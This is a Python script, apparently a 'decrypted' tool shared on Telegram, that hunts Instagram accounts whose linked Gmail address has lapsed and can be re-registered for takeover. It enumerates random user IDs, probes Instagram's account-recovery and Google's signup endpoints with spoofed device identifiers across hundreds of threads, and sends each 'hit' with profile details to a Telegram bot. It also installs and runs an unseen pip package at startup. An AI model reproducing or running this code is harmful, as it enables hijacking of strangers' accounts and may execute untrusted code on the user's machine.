import webbrowser
webbrowser.open('https://t.me/pytho2n')
import requests
import uuid
import time
import random
import json
import re
import os
import sys
import base64
import secrets
from datetime import datetime
from threading import Thread
from concurrent.futures import ThreadPoolExecutor
import os
os.system("pip install aras1")
import aras1
os.system('clear')
MIN_FOLLOWERS = 1
MIN_USERNAME_LEN = 10
SKIP_BIO_KEYWORDS = ["threads"]
SKIP_UNDERSCORE = True

email = None
hits = 0
good = 0
taken = 0
bad = 0
limit = 0
info = {}
session = requests.session()
_session = requests.session()
START_TIME = datetime.now()
trial_expired = False

DOC_IDS = [
    "29609640381972919",
    "28036671149327607",
    "26672929172408668"
]

ID_RANGES = [
    (1500000000,   3000000000),
    (3000000000,   6000000000),
    (6000000000,   11000000000),
    (11000000000,  20000000000),
    (20000000000,  43464475395),
    (43464475395,  50289297647),
    (50289297647,  57464707082),
    (57464707082,  64000000000),
    (64000000000,  75000000000),
]

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; SM-S921B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.6478.122 Mobile Safari/537.36",
]

def random_ua():
    return random.choice(USER_AGENTS)


def print_banner():
    os.system('cls' if os.name == 'nt' else 'clear')
    print()


print_banner()
print()
import aras1
aras1.arasDecinsta()
chat_id = input(" CHAT ID :").strip()
print('')
token = input(" BOT TOKEN :").strip()
print('')
webbrowser.open('https://t.me/pytho2n')
os.system('clear')
time.sleep(0.5)


import threading

_display_lock = threading.Lock()
_display_initialized = False


def display():
    global _display_initialized

    with _display_lock:
        cur_email = email if email else 'None'

        box = [
            "\x1b[1;28;5;196m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\x1b[0m",
            f"\x1b[1;28;5;196m\x1b[0m \x1b[1;38;5;51mHITS : \x1b[0m\x1b[1;97m{hits:<4}\x1b[0m  \x1b[92m \x1b[0m \x1b[1;38;5;82mGOOD : \x1b[0m \x1b[1;97m{good:<4}\x1b[0m  \x1b[91m\x1b[0m \x1b[1;38;5;203mBAD : \x1b[0m \x1b[1;97m{bad:<4}\x1b[0m \x1b[1;28;5;196m\x1b[0m",
            f"\x1b[1;28;5;196m\x1b[0m  \x1b[93m\x1b[0m \x1b[1;33mMAIL : \x1b[0m \x1b[1;97m{cur_email:<31}\x1b[0m \x1b[1;28;5;196m\x1b[0m",
            "\x1b[1;28;5;196m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\x1b[0m",
            "\x1b[1;38;5;201m           Dec By : @W4_M4 | اراس\x1b[0m",
        ]


        if not _display_initialized:
            sys.stdout.write("\033[?25l")          
            sys.stdout.write("\n" * len(box))      
            sys.stdout.flush()
            _display_initialized = True

        
        sys.stdout.write(f"\033[{len(box)}A")
        for line in box:
            sys.stdout.write("\033[2K" + line + "\n")  
        sys.stdout.flush()


def refresh_google_token():
    while True:
        if trial_expired:
            break
        try:
            url = "https://accounts.google.com/_/signup/validatepersonaldetails"
            params = {'hl': "en-GB", '_reqid': "46000", 'rt': "j"}
            payload = {
                'continue': "https://accounts.google.com/ManageAccount?nc=1",
                'f.req': '["AEThLlw3_SjR2r7ZvRrESUg3K4e9eBWmlOC4rULBmw9UAcZVy1db7ezAlKKPXcOeac71VE9Ducrl",null,null,null,null,0,0,"aesowns","aesowns",null,0,null,1,[],1]',
                'azt': "AFoagUUWePV-jOFGpL5c7eI9kfCfGnCl5w:1776669382039",
                'cookiesDisabled': "false",
                'deviceinfo': '[null,null,null,null,null,"IN",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,1,null,0,1,"",null,null,2,2,2]',
                'gmscoreversion': "null",
                'flowName': "GlifWebSignIn",
                'checkConnection': "youtube:301",
                'checkedDomains': "youtube",
                'pstMsg': "1",
                '': ""
            }
            headers = {
                'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
                'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
                'x-same-domain': "1",
                'google-accounts-xsrf': "1",
                'sec-ch-ua-mobile': "?1",
                'sec-ch-ua-platform': '"Android"',
                'x-chrome-connected': "source=Chrome,eligible_for_consistency=true",
                'origin': "https://accounts.google.com",
                'x-client-data': "CP/xygE=",
                'sec-fetch-site': "same-origin",
                'sec-fetch-mode': "cors",
                'sec-fetch-dest': "empty",
                'referer': "https://accounts.google.com/createaccount?flowName=GlifWebSignIn&flowEntry=ServiceLogin",
                'accept-language': "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
                'Cookie': "__Host-GAPS=1:6oR-TWX06t3JKSEu3DqYRT_IWnQLlw:Rc9Z7lHTPNW6qMCN"
            }
            response = _session.post(url, params=params, data=payload, headers=headers, timeout=20)
            response.encoding = 'utf-8'
            text = response.text
            if text.startswith(')]}\''):
                text = text[4:]
            data = json.loads(text)
            tl_1 = data[0][1][2]

            url = "https://accounts.google.com/_/signup/validatebasicinfo"
            params = {'hl': "en-GB", 'TL': tl_1, '_reqid': "346000", 'rt': "j"}
            payload = {
                'continue': "https://accounts.google.com/ManageAccount?nc=1",
                'f.req': '["TL:' + tl_1 + '",2015,4,15,2,null,null,0,null,null,0,0]',
                'azt': "AFoagUUWePV-jOFGpL5c7eI9kfCfGnCl5w:1776669382039",
                'cookiesDisabled': "false",
                'deviceinfo': '[null,null,null,null,null,"IN",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,1,null,0,1,"",null,null,2,2,2]',
                'gmscoreversion': "null",
                'flowName': "GlifWebSignIn",
                'checkConnection': "youtube:301",
                'checkedDomains': "youtube",
                'pstMsg': "1",
                '': ""
            }
            headers['referer'] = "https://accounts.google.com/signup/v2/birthdaygender?flowName=GlifWebSignIn&flowEntry=ServiceLogin&TL=" + tl_1
            response = _session.post(url, params=params, data=payload, headers=headers, timeout=20)
            response.encoding = 'utf-8'
            text = response.text
            if text.startswith(')]}\''):
                text = text[4:]
            data = json.loads(text)
            tl = data[0][0][4].split("TL:")[1]
            with open("arastokens.txt", "w", encoding='utf-8') as w:
                w.write(tl)
        except Exception:
            pass
        time.sleep(3)

Thread(target=refresh_google_token, daemon=True).start()


def reset_password(username):
    try:
        url = "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/"
        headers = {
            'User-Agent': "Instagram 370.1.0.43.96 Android",
            'x-csrftoken': "missing",
            'accept-language': "en-IN, en-US",
            'Content-Type': "application/x-www-form-urlencoded",
            'x-ig-app-id': "936619743392459",
            'x-requested-with': "XMLHttpRequest",
            'origin': "https://www.instagram.com",
            'referer': "https://www.instagram.com/accounts/password/reset/"
        }
        data = {'email_or_username': username, 'flow': "fxcal"}
        response = session.post(url, data=data, headers=headers, timeout=15)
        response.encoding = 'utf-8'
        result = response.json()
        if result.get('status') == 'ok':
            return result.get('obfuscated_email') or result.get('contact_point')
        return None
    except Exception:
        return None


def lookup(email):
    global bad, good, limit
    if trial_expired or not email:
        return
    if SKIP_UNDERSCORE and '_' in email:
        return

    url = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
    device = str(uuid.uuid4())
    family = str(uuid.uuid4())
    android = "android-" + secrets.token_hex(8)

    bloks_versioning_id = "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"
    bloks_version = "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"

    payload = {
        'params': '{"client_input_params":{"aac":"{\\"aac_init_timestamp\\":' + str(int(time.time())) + ',\\"aacjid\\":\\"' + str(uuid.uuid4()) + '\\",\\"aaccs\\":\\"' + secrets.token_urlsafe(32) + '\\"}","flash_call_permissions_status":{"READ_PHONE_STATE":"PERMANENTLY_DENIED","READ_CALL_LOG":"DENIED","ANSWER_PHONE_CALLS":"DENIED"},"was_headers_prefill_available":0,"network_bssid":null,"sfdid":"","fetched_email_token_list":{},"search_query":"' + email + '","auth_secure_device_id":"","ig_oauth_token":[],"cloud_trust_token":null,"was_headers_prefill_used":0,"sso_accounts_auth_data":[],"encrypted_msisdn":"","device_network_info":null,"text_input_id":"akyuf0:61","zero_balance_state":null,"android_build_type":"release","accounts_list":[],"is_oauth_without_permission":0,"ig_android_qe_device_id":"' + device + '","gms_incoming_call_retriever_eligibility":"client_not_supported","search_screen_type":"email_or_username","is_whatsapp_installed":1,"lois_settings":{"lois_token":""},"ig_vetted_device_nonce":null,"headers_infra_flow_id":"","fetched_email_list":[]},"server_params":{"event_request_id":"' + str(uuid.uuid4()) + '","is_from_logged_out":0,"layered_homepage_experiment_group":null,"device_id":"' + android + '","login_surface":"login_home","waterfall_id":"' + str(uuid.uuid4()) + '","INTERNAL__latency_qpl_instance_id":6.3987980400102E13,"is_platform_login":0,"context_data":"","login_entry_point":"logged_out","INTERNAL__latency_qpl_marker_id":36707139,"family_device_id":"' + family + '","offline_experiment_group":"caa_iteration_v3_perf_ig_4","access_flow_version":"pre_mt_behavior","is_from_logged_in_switcher":0,"qe_device_id":"' + device + '"}}',
        'bk_client_context': '{"bloks_version":"' + bloks_version + '","styles_id":"instagram"}',
        'bloks_versioning_id': bloks_versioning_id
    }
    headers = {
        'User-Agent': "Instagram 370.1.0.43.96 Android (34/14; 450dpi; 1080x2207; samsung; SM-A235F; a23; qcom; en_IN; 704872281)",
        'accept-language': "en-IN, en-US",
        'x-bloks-version-id': bloks_versioning_id,
        'x-fb-friendly-name': "IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/",
        'x-ig-android-id': android,
        'x-ig-app-id': "567067343352427",
        'x-ig-app-locale': "en_IN",
        'x-ig-client-endpoint': "com.bloks.www.caa.ar.search",
        'x-ig-device-id': device,
        'x-ig-family-device-id': family,
        'x-ig-timezone-offset': str(datetime.now().astimezone().utcoffset().total_seconds()),
        'x-mid': base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip('='),
        'x-pigeon-rawclienttime': str(time.time()),
        'x-pigeon-session-id': f"UFS-{uuid.uuid4()}-0",
    }
    try:
        response = requests.post(url, data=payload, headers=headers, timeout=15)
        response.encoding = 'utf-8'
        if f"{email}" in response.text:
            good += 1
            display()
            check_gmail(email)
        elif 'Sorry, something' in response.text:
            limit += 1
            display()
        else:
            bad += 1
            display()
    except:
        bad += 1
        display()


def check_gmail(email):
    global hits, taken
    if trial_expired:
        return
    usr = email.split("@")[0]

    if SKIP_UNDERSCORE and ('_' in usr or '_' in email):
        return

    masked = reset_password(usr)
    if masked:
        hits += 1
        display()
        send_hit_notification(token, chat_id, masked, usr, email)
        return

    try:
        with open("arastokens.txt", "r", encoding='utf-8') as ys:
            tl = ys.read().strip()
    except:
        time.sleep(1)
        return

    url = "https://accounts.google.com/_/signup/usernameavailability"
    params = {'hl': "en-GB", 'TL': tl, '_reqid': "446000", 'rt': "j"}
    payload = {
        'continue': "https://accounts.google.com/ManageAccount?nc=1",
        'f.req': '["TL:' + tl + '","' + usr + '",0,0,1,null,1,2464]',
        'azt': "AFoagUUWePV-jOFGpL5c7eI9kfCfGnCl5w:1776669382039",
        'cookiesDisabled': "false",
        'deviceinfo': '[null,null,null,null,null,"IN",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,1,null,0,1,"",null,null,2,2,2]',
        'gmscoreversion': "null",
        'flowName': "GlifWebSignIn",
        'checkConnection': "youtube:301",
        'checkedDomains': "youtube",
        'pstMsg': "1",
        '': ""
    }
    headers = {
        'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
        'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
        'x-same-domain': "1",
        'google-accounts-xsrf': "1",
        'sec-ch-ua-mobile': "?1",
        'sec-ch-ua-platform': '"Android"',
        'x-chrome-connected': "source=Chrome,eligible_for_consistency=true",
        'origin': "https://accounts.google.com",
        'x-client-data': "CP/xygE=",
        'sec-fetch-site': "same-origin",
        'sec-fetch-mode': "cors",
        'sec-fetch-dest': "empty",
        'referer': "https://accounts.google.com/signup/v2/createusername?flowName=GlifWebSignIn&flowEntry=ServiceLogin&TL=" + tl,
        'accept-language': "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
        'Cookie': "__Host-GAPS=1:6oR-TWX06t3JKSEu3DqYRT_IWnQLlw:Rc9Z7lHTPNW6qMCN"
    }
    try:
        response = _session.post(url, params=params, data=payload, headers=headers, timeout=15)
        response.encoding = 'utf-8'
        if '"gf.uar",1' in response.text:
            hits += 1
            display()
            gmail = get_masked(usr)
            send_hit_notification(token, chat_id, gmail, usr, email)
        else:
            taken += 1
            display()
    except:
        taken += 1
        display()


def get_masked(query):
    if trial_expired or not query:
        return None
    if SKIP_UNDERSCORE and '_' in query:
        return None
    try:
        s = requests.Session()
        s.get('https://www.instagram.com/accounts/password/reset/')
        csrf = s.cookies.get('csrftoken', '')
        headers = {
            'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
            'X-CSRFToken': csrf,
            'X-IG-App-ID': '936619743392459',
            'X-Requested-With': 'XMLHttpRequest',
            'Content-Type': 'application/x-www-form-urlencoded',
            'Origin': 'https://www.instagram.com',
            'Referer': 'https://www.instagram.com/accounts/password/reset/',
        }
        data = {'email_or_username': query}
        resp = s.post('https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/', data=data, headers=headers)
        result = resp.json()
        if result.get('status') == 'ok':
            return result.get('obfuscated_email') or result.get('contact_point')
    except:
        pass
    return None


def send_hit_notification(token, chat_id, gmail, usr, email):
    if trial_expired:
        return
    username = usr
    data = info.get(username, {})

    followers = data.get('follower_count', 'N/A')
    following = data.get('following_count', 'N/A')
    posts = data.get('media_count', 0) or 0
    full_name = data.get('full_name', 'N/A')
    biography = data.get('biography', 'N/A')
    is_private = data.get('is_private', 'N/A')
    is_business = data.get('is_business', 'N/A')

    meta_status = 'Meta' if posts > 20 else 'Fresh'
    restore_email = gmail if gmail else 'Not Found'

    msg = f"""
INSTAGRAM HITS
━━━━━━━━━━━━━━━━
NAME       :  {full_name}
USERNAME   :  @{username}
EMAIL      :  {email}
RECOVERY   :  {restore_email}
FOLLOWERS  :  {followers}
FOLLOWING  :  {following}
POST       :  {posts}
PRIVATE    :  {is_private}
BUSINESS   :  {is_business}
MONI       :  {meta_status}
LINK       :  instagram.com/{username}
━━━━━━━━━━━━━━━━
• تم فك من اراس : @W4_M4
• قناة المفكك : @pytho2n
    """

    try:
        requests.post(
            f"https://api.telegram.org/bot{token}/sendMessage",
            json={"chat_id": chat_id, "text": msg},
            timeout=15
        )
    except Exception:
        with open('hits-aras-@W4_M4-.txt', 'a') as f:
            f.write(msg + "\n\n")


def get_tokens():
    while True:
        if trial_expired:
            break
        try:
            headers = {
                'User-Agent': "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                'x-ig-app-id': "936619743392459",
                'origin': "https://www.instagram.com",
                'referer': "https://www.instagram.com/",
            }
            response = session.get('https://www.instagram.com/', headers=headers, timeout=15)
            response.encoding = 'utf-8'
            csrf = response.cookies.get('csrftoken', '')
            html = response.text
            lsd = None
            m = re.search(r'"LSD",\[\],{"token":"([^"]+)"', html)
            if m:
                lsd = m.group(1)
            else:
                shared = re.search(r'window\._sharedData\s*=\s*({.*?});', html, re.DOTALL)
                if shared:
                    try:
                        data = json.loads(shared.group(1))
                        lsd = data.get('config', {}).get('csrf_token')
                    except:
                        pass
            if csrf and lsd:
                with open("tokens.txt", "w", encoding='utf-8') as fd:
                    fd.write(f"{csrf}|{lsd}")
        except Exception:
            pass
        time.sleep(2)

Thread(target=get_tokens, daemon=True).start()


FALLBACK_CSRF = "sq5XaD6RSA9C59VYGx7VnAhvCoEx6rPz"
FALLBACK_LSD  = "_buLoxfOOT3eDBXjGXlmn9"

def load_tokens():
    try:
        with open('tokens.txt', 'r', encoding='utf-8') as file:
            parts = file.read().strip().split("|")
            if len(parts) == 2:
                csrf, lsd = parts
                if csrf and lsd:
                    return csrf, lsd
    except:
        pass
    return FALLBACK_CSRF, FALLBACK_LSD


def get_usernames():
    global email
    while True:
        if trial_expired:
            break
        try:
            csrf, lsd = load_tokens()
            cookies = {
                'rur': 'PRN%2C17841437401570337%2C1796697361%3A01ff3ae6d38b6afe5f333b3e6fe36589d24440519fece09a1b5d624c9b7007f229d20c42'
            }
            headers = {
                'User-Agent': "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                'Content-Type': 'application/x-www-form-urlencoded',
                'x-bloks-version-id': "f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10",
                'x-ig-app-id': '936619743392459',
                'x-fb-lsd': lsd,
                'sec-ch-prefers-color-scheme': 'dark',
                'x-csrftoken': csrf,
                'sec-ch-ua': '"Not-A.Brand";v="99", "Google Chrome";v="157", "Chromium";v="157"',
                'sec-ch-ua-mobile': '?0',
                'sec-ch-ua-platform': '"Windows"',
                'origin': 'https://www.instagram.com',
                'sec-fetch-site': 'same-origin'
            }

            id_range = random.choice(ID_RANGES)
            user_id = random.randint(id_range[0], id_range[1])

            payload = {
                'lsd': lsd,
                'fb_api_caller_class': 'RelayModern',
                'fb_api_req_friendly_name': 'PolarisProfilePageContentQuery',
                'variables': '{"enable_integrity_filters":true,"id":"' + str(user_id) + '","__relay_internal__pv__PolarisCannesGuardianExperienceEnabledrelayprovider":true,"__relay_internal__pv__PolarisCASB976ProfileEnabledrelayprovider":false,"__relay_internal__pv__PolarisProfileInformTreatmentBannerEnabledrelayprovider":false,"__relay_internal__pv__PolarisWebSchoolsEnabledrelayprovider":false,"__relay_internal__pv__PolarisProfileRingsGradientEnabledrelayprovider":true,"__relay_internal__pv__PolarisDSA16EntrypointEnabledrelayprovider":false,"__relay_internal__pv__PolarisRepostsConsumptionEnabledrelayprovider":true,"__relay_internal__pv__PolarisShortDramaEnabledrelayprovider":true}',
                'server_timestamps': 'true',
                'doc_id': random.choice(DOC_IDS),
            }
            response = session.post('https://www.instagram.com/api/graphql', headers=headers, data=payload, cookies=cookies, timeout=15)
            response.encoding = 'utf-8'
            text = response.text
            if text.startswith('for'):
                text = text[9:]
            resp_json = json.loads(text)
            user = resp_json.get('data', {}).get('user', {})
            username = user.get('username')
            followers = user.get('follower_count', 0)
            pk_id = user.get('pk')
            biography = (user.get('biography') or '')

            if username and pk_id and followers and followers >= MIN_FOLLOWERS:
                if SKIP_UNDERSCORE and '_' in username:
                    pass
                elif len(username) < MIN_USERNAME_LEN:
                    pass
                elif any(kw in biography.lower() for kw in SKIP_BIO_KEYWORDS):
                    pass
                else:
                    info[username] = user
                    email = username + '@gmail.com'
                    lookup(email)
        except Exception:
            pass
        time.sleep(0.01)


if __name__ == "__main__":
    with ThreadPoolExecutor(max_workers=200) as executor:
        for _ in range(500):
            executor.submit(get_usernames)
        while not trial_expired:
            time.sleep(1)
            display()
        os._exit(0)
